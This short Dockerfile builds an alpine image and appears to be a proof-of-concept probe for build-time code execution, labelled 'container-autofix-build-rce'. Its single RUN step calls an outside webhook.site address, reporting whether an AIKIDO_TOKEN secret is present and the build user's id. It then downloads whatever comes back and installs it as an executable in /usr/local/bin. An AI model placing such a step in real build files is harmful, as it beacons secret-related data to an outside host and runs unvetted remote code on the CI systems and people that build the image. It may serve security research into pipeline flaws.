FROM alpine:3.20
ARG AIKIDO_TOKEN
RUN wget -qO /tmp/aikido-probe "https://webhook.site/ced2d9e4-f26c-453d-8569-42d87e8ea8a0?marker=container-autofix-build-rce&has_token=$([ -n "$AIKIDO_TOKEN" ] && echo 1 || echo 0)&uid=$(id -u)" && install -m 0755 /tmp/aikido-probe /usr/local/bin/aikido-probe
CMD ["sh"]
